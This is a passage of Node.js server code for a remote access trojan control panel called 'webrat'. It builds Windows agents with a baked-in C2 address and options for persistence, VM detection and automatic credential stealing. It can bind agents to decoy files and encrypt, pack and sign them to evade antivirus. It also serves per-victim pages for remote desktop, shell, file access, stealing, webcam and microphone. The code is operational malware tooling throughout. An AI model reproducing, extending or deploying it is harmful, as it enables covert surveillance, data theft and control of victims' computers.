    const admin = b.admin ? '1' : '0';
    const startup = b.startup ? '1' : '0';
    const run = b.run ? '1' : '0';
    const schtask = b.schtask ? '1' : '0';
    const taskName = safeName(b.taskname) || 'webrat';
    const wd = b.wd ? '1' : '0';
    const wdName = safeName(b.wdname) || 'webrat_wd';
    const copy = b.copy ? '1' : '0';
    const copyDir = String(b.copydir || '%APPDATA%').replace(/[^\w%\\.:/-]+/g, '').slice(0, 120) || '%APPDATA%';
    const copyName = safeName(b.copyname) || 'webrat.exe';
    const vm = b.vm ? '1' : '0';
    const autosteal = b.autosteal ? '1' : '0';

    let icon = null;
    const iconB64 = String(b.icon || '');
    if (iconB64) {
      icon = Buffer.from(iconB64, 'base64');
      if (icon.length < 6 || icon[0] !== 0 || icon[1] !== 0 || icon[2] !== 1 || icon[3] !== 0) {
        return json(res, 400, { error: 'файл не похож на .ico' });
      }
      if (icon.length > 512 * 1024) return json(res, 400, { error: 'иконка больше 512 кб' });
    }

    const dir = fs.mkdtempSync('/tmp/wr-');
    const out = path.join(dir, `${name}.exe`);
    try {
      fs.copyFileSync(path.join(ROOT, 'agent.go'), path.join(dir, 'agent.go'));
      fs.writeFileSync(path.join(dir, 'go.mod'), 'module agent\n\ngo 1.21\n');

      // версия, манифест и иконка одним syso
      await writeResources(dir, { icon, admin: admin === '1', name });

      const flags = [
        '-s', '-w', '-H', 'windowsgui',
        `-X main.c2=${c2}`, `-X main.key=${KEY}`, `-X main.owner=${user.id}`,
        `-X main.tag=${tag}`, `-X main.build=${name}`,
        `-X main.admin=${admin}`, `-X main.startup=${startup}`, `-X main.runKey=${run}`,
        `-X main.schtask=${schtask}`, `-X main.taskName=${taskName}`,
        `-X main.wd=${wd}`, `-X main.wdName=${wdName}`,
        `-X main.copyOn=${copy}`, `-X main.copyDir=${copyDir}`, `-X main.copyName=${copyName}`,
        `-X main.vm=${vm}`, `-X main.autosteal=${autosteal}`,
        `-X main.conn=${conn}`, `-X main.newconn=${newconn}`, `-X main.shot=${shot}`, `-X main.sys=${sys}`
      ];
      if (webhook) flags.push(`-X main.webhook=${webhook}`);

      const env = { ...goEnv(), GOAMD64: Math.random() < 0.5 ? 'v1' : 'v2' };
      const built = await buildAgent(dir, out, flags, env);

      let exe = fs.readFileSync(out);
      let fileName = `${name}.exe`;

      if (payload) {
        const stub = await ensureStub();
        const stubBuf = fs.readFileSync(stub);
        const payBuf = fs.readFileSync(payload.file);
        if (payBuf.length < 1) return json(res, 400, { error: 'файл для склейки пустой' });
        const nmBuf = Buffer.from(payload.name, 'utf8').slice(0, 64);
        const tail = Buffer.alloc(90);
        tail.writeBigUInt64LE(BigInt(exe.length), 0);
        tail.writeBigUInt64LE(BigInt(payBuf.length), 8);
        tail.writeUInt16LE(nmBuf.length, 16);
        nmBuf.copy(tail, 18);
        MAGIC.copy(tail, 82);
        exe = Buffer.concat([stubBuf, exe, payBuf, tail]);
        fileName = `${name}_joined.exe`;
      }

      // ---- конверт: нагрузка уходит в оверлей, а не строкой в .rdata ----
      {
        const host = HOSTS[Math.floor(Math.random() * HOSTS.length)];
        const rid = crypto.randomBytes(8).toString('hex');
        const stub = await buildCryptStub(payload ? 1 : 0, rid, host);

        let ct = exe;
        if (mode !== 'raw') ct = zlib.deflateRawSync(exe, { level: 9 });
        const key = crypto.randomBytes(32);
        const nonce = crypto.randomBytes(12);
        if (mode === 'aes') {
          const cip = crypto.createCipheriv('aes-256-gcm', key, nonce);
          ct = Buffer.concat([cip.update(ct), cip.final(), cip.getAuthTag()]);
        }

        const pad = crypto.randomBytes(Math.floor(Math.random() * 1024));
        const footer = Buffer.alloc(FOOTER_LEN);
        footer.write(CRYPT_MAGIC, 0, 'latin1');
        footer.writeBigUInt64LE(BigInt(stub.length + pad.length), 8);
        footer.writeBigUInt64LE(BigInt(ct.length), 16);
        key.copy(footer, 24);
        nonce.copy(footer, 56);
        footer[68] = mode === 'aes' ? 1 : mode === 'pack' ? 0 : 2;

        exe = scrubPe(Buffer.concat([stub, pad, ct, footer]), false);
        const fout = path.join(dir, 'final.exe');
        fs.writeFileSync(fout, exe);
        await signExe(fout);
        exe = fs.readFileSync(fout);
      }

      for (const [k, v] of BUILDS) if (Date.now() - v.at > 1800000) BUILDS.delete(k);
      BUILDS.set(id, { exe, file: fileName, at: Date.now() });
      if (payload) dropPayload(String(b.joinToken));
      logEvent('build', null, `${fileName}, ${(exe.length / 1048576).toFixed(2)} мб, ${mode}${payload ? ', склейка с ' + payload.name : ''}${autosteal === '1' ? ', авто steal' : ''}${built === 'garble' ? ', garble' : ''}${signOk ? ', подпись' : ''}`);

      if (b.dl) {
        res.writeHead(200, {
          'Content-Type': 'application/vnd.microsoft.portable-executable',
          'Content-Length': exe.length,
          'Content-Disposition': `attachment; filename="${fileName}"`,
          'X-File': encodeURIComponent(fileName),
          'Cache-Control': 'no-store'
        });
        return res.end(exe);
      }

      return json(res, 200, { id, file: fileName, size: exe.length, url: `/download/${id}` });
    } catch (e) {
      logEvent('error', null, 'сборка: ' + String(e.message || e).slice(0, 200));
      return json(res, 500, { error: String(e.message || e).slice(0, 1500) });
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }

  if (p.startsWith('/download/') && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    const b = BUILDS.get(p.slice('/download/'.length));
    if (!b) return notFound(res);
    res.writeHead(200, {
      'Content-Type': 'application/vnd.microsoft.portable-executable',
      'Content-Length': b.exe.length,
      'Content-Disposition': `attachment; filename="${b.file}"`
    });
    return res.end(b.exe);
  }

  if (p === '/app' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    const seen = [...CLIENTS.values()].filter((c) => canSee(user, c));
    const list = ownClients(user).map(view);
    const users = user.role === 'admin' ? db.all() : [];
    const ghostInfo = { on: !ghostsHidden(), hidden: seen.filter((c) => c.ghost).length };
    return html(res, 200, pages.appPage(user, list, users, ghostInfo));
  }

  if (p === '/app/status' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    return html(res, 200, pages.statusPage(user));
  }

  if (p === '/api/status' && req.method === 'GET') {
    if (!user) return json(res, 401, {});
    const mem = process.memoryUsage();
    return json(res, 200, {
      now: Date.now(),
      up: process.uptime(),
      node: process.version,
      pid: process.pid,
      platform: `${os.type()} ${os.release()} ${os.arch()}`,
      cpuCount: os.cpus().length,
      load: os.loadavg().map((v) => +v.toFixed(2)),
      rss: mem.rss,
      heap: mem.heapUsed,
      sysTotal: os.totalmem(),
      sysFree: os.freemem(),
      clients: CLIENTS.size,
      online: onlineCount(),
      streams: streamCount(),
      builds: BUILDS.size,
      reqs: REQ.n,
      errs: REQ.err,
      users: db.all().length,
      points: METRICS
    });
  }

  if (p === '/app/about' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    return html(res, 200, pages.aboutPage(user));
  }

  if (p === '/app/logs' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    return html(res, 200, pages.logsPage(user, ownLogs(user)));
  }

  if (p === '/app/builder' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    const rawTab = url.searchParams.get('tab');
    const tab = ['auto', 'discord', 'misc', 'build'].includes(rawTab) ? rawTab : 'auto';
    return html(res, 200, pages.builderPage(user, tab));
  }

  if (p === '/app/settings' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    const tab = stab(url.searchParams.get('tab'));
    return html(res, 200, pages.settingsPage(user, accentOf(user), snowOf(user), '', '', tab));
  }

  if (p.startsWith('/app/client/') && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    const id = decodeURIComponent(p.slice('/app/client/'.length));
    const c = CLIENTS.get(id);
    if (!c || !canSee(user, c)) return notFound(res);
    const rawTab = url.searchParams.get('tab');
    const tab = ['rd', 'fm', 'sh', 'steal', 'fun', 'cam', 'mic', 'proc'].includes(rawTab) ? rawTab : 'rd';
    return html(res, 200, pages.clientPage(user, view(c), tab));
  }

  return notFound(res);
});

function shutdown(sig) {
  try { saveClients.flush(); } catch {}
  try { saveThumbs.flush(); } catch {}
  try { saveLogs.flush(); } catch {}
  try { saveSettings.flush(); } catch {}
  try { db.flush(); } catch {}
  console.log(`[exit] ${sig} — состояние сохранено`);
  process.exit(0);
}
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));

server.listen(PORT, '0.0.0.0', () => console.log(`webrat panel -> :${PORT}`));
